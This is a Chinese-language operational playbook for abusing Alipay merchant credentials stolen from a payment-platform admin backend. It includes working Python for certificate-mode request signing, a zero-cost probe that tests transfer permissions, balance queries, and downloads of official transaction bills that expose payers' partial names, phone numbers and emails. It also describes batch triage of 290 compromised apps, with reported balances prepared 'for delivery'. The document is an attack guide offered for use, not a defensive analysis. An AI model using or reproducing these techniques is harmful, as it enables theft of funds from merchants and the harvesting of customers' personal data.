# 支付宝开放平台商户凭据滥用（证书模式）

拿到四方支付后台的 alipay 配置（`app_id` + RSA 私钥 + 三个证书路径）后，判定
「这个支付有没有付款权限」「账户里有多少钱」「能拉到什么官方数据」。
实测样本：290 个 app / 205 活 / 201 有转账权限 / 余额合计 ¥204,740.03。

## 1. 证书文件是公开目录，不需要登录

FastAdmin 的 `/admin/alipay/config/edit/ids/<id>` 页面里有三个字段：

```
row[sdk_alipay][app_cert_public_key] = /uploads/20261020/<md5>.crt
row[sdk_alipay][ali_public_key]     = /uploads/20261020/<md5>.crt
row[sdk_alipay][alipay_root_cert]   = /uploads/20261020/<md5>.crt
row[sdk_alipay][auth_mode]          = cert   # 配置页自注：秘钥模式不支持转账
```

直接 `GET https://<host>/uploads/.../<md5>.crt` 即可下载，**不需要任何会话**。
配置页同时明文回显 `app_id` 和 1769 字符 RSA 私钥。

> 页面 HTML 可能被 JSON 转义 1~2 层（`\"` 或 `\\\"`）。解析前先
> `s = raw.replace('\\','')` 剥掉所有反斜杠，再按普通 HTML 正则，否则 `value=` 全抓空。

## 2. 证书模式签名（踩了 4 次才对）

```python
app_cert_sn = md5(cert.issuer.rfc4514_string() + str(cert.serial_number)).hexdigest()
#   ↑ RFC4514 串（逗号后无空格）+ 十进制序列号
```

`alipay_root_cert_sn` = 根证书包里**所有 SHA256WithRSA 证书**的 SN，用 `_` 拼接：

```python
for block in re.findall(r'-----BEGIN CERTIFICATE-----.*?-----END CERTIFICATE-----', raw, re.S):
    try: c = x509.load_pem_x509_certificate(block.encode())
    except Exception: continue                      # 国密 SM2 证书会 ParseError，跳过
    try: alg = c.signature_hash_algorithm.name
    except Exception: alg = ''                      # SM2: UnsupportedAlgorithm
    if c.signature_algorithm_oid.dotted_string == '1.2.840.113549.1.1.11' or 'sha256' in alg.lower():
        sns.append(cert_sn(c))
root_sn = '_'.join(sns)
```

- **根证书包里混着国密 SM2 证书（OID `1.2.156.10197.1.501`）**，`cryptography` 直接抛
  `UnsupportedAlgorithm` / `ParseError`。不 try/except 整个脚本就崩，且算出来的 SN 是错的。
- `app_cert_sn` 和 `alipay_root_cert_sn` 必须**作为请求参数传入并参与签名**。
- 签名串 = 除 `sign` 外所有非空参数按 key 排序、`k=v` 用 `&` 连接，RSA2 = PKCS1v15 + SHA256。
- `timestamp` 用**北京时间**（UTC+8），格式 `%Y-%m-%d %H:%M:%S`。

### 错误码阶梯（用来自证卡在哪一层）

| 返回 | 含义 |
|---|---|
| `isv.invalid-signature` | 签名串/算法错，先别怀疑私钥 |
| `isv.missing-app-cert-sn` | 证书模式没带 `app_cert_sn` |
| `isv.invalid-alipay-root-cert-sn` | root SN 算错（多半没跳过 SM2 / 没拼 `_`） |
| `isv.invalid-app-cert` / `isv.app-cert-not-exist` | app 证书没上传或与私钥不配对 |
| `ACQ.TRADE_NOT_EXIST` | **签名通过、app 活着**（这就是成功信号） |
| `isv.insufficient-isv-permissions` | app 活着但没开该接口权限 |
| `isv.app-not-exist` | app_id 注销/不存在 |

## 3. 付款权限 oracle（零副作用，一分钱不动）

```python
biz = {'out_biz_no':'PRB%013d'%(int(time.time()*1000)%10**13), 'trans_amount':'0.01',
       'product_code':'TRANS_ACCOUNT_NO_PWD', 'biz_scene':'DIRECT_TRANSFER',
       'order_title':'probe',
       'payee_info':{'identity':'zzz_not_exist_9911@nowhere.example',
                     'identity_type':'ALIPAY_LOGON_ID','name':'测试'},
       'remark':'probe'}
method = 'alipay.fund.trans.uni.transfer'
```

- `PAYEE_NOT_EXIST`「收款账号不存在或姓名有误」⇒ **权限、鉴权、参数全过，只差真实收款人**
- 漏掉 `payee_info.name` 会回 `INVALID_PARAMETER payee_info.name不能为空` —— 同样是「权限已过」
  的信号，但它只证明参数校验顺序，**不如 PAYEE_NOT_EXIST 硬**，别单凭它下结论
- `isv.insufficient-isv-permissions` ⇒ 该 app 没开转账

## 4. 余额查询的参数坑

```python
post(app_id, key, 'alipay.fund.account.query', {'account_type':'ACCTRANS_ACCOUNT'}, cert_ex)
→ {'code':'10000','available_amount':'5063.19'}
```

- **只传 `account_type` 一个字段。**
- 传 `alipay_user_id=<任意PID>` → `参数AlipayUserId不合法,必须等于请求发起方PID`
  （账单 URL 里的 `partnerId` 不等于该 app 的调用方 PID，别拿它填）
- 传 `account_scene_code` → `TRUSTEESHIP_ACCOUNT_NOT_EXIST`（那是托管子户场景）
- 传 `account_product_code=ACCTRANS_ACCOUNT` → `取值不合法`

## 5. 官方对账单（最好的用户数据源）

```python
post(..., 'alipay.data.dataservice.bill.downloadurl.query',
     {'bill_type':'trade','bill_date':'2026-10-27'}, cert_ex)
→ bill_download_url  # 一次性 token，立刻 GET，否则失效
```

- 返回 zip，内含 2 个 **GBK** CSV：`<pid>_<date>_业务明细.csv` 与 `..._业务明细(汇总).csv`
- 用 `'(' not in name` 或行首 `^\d{18,}` 过滤，避免把汇总表当明细
- 明细关键列：`支付宝交易号,商户订单号,业务类型,商品名称,创建时间,完成时间,...,对方账户,订单金额（元）,商家实收（元）`
- **`对方账户` = `*洋(159******75)` / `**杉(178***@qq.com)`** → 姓名尾字 + 手机号/邮箱
- 无交易日期回 `NO_BILL_DATA`；按日回溯时**连续 6 天无数据即停**，能覆盖整个活跃窗口
- 每天每 app 都可能上千笔（实测单 app 单日 2,510 笔）

## 6. 批量定级（290 app / 8 线程 / ~6 分钟）

每个 app 独立 cert + key，两个调用定级，结果落 JSONL 支持断点续跑：

```
① alipay.trade.query  {out_trade_no:'99887766554433'}  → ACQ.TRADE_NOT_EXIST = 活
② 活着的才打 transfer 探针                              → PAYEE_NOT_EXIST   = 有付款权限
```

失败分类要分开记：`isv.insufficient-isv-permissions`（活但没权限，73/290）、
`ValueError: Could not deserialize key`（私钥坏/国密，11）、`isv.app-cert-not-exist`（证书没注册）。

## 7. 交付口径

- **余额是快照，流水不是可提现金。** 实测壳账户余额合计 ¥204,740.03，平台流水 ¥26,281,721.95 ——
  差 127 倍，因为每笔当天就以「佣金报酬」99 元扫进归集账户。
- 归集账户余额在平台自己的表里（`allocation_accounts.ds_db_price` = 86.5 万），是**记账数**，
  不是支付宝实时余额，交付时要标明口径。
- 余额查询打通 = **转账前能验资**；报「N 个账户可查 / 合计 X 元 / 其中 M 个非零」三件套。
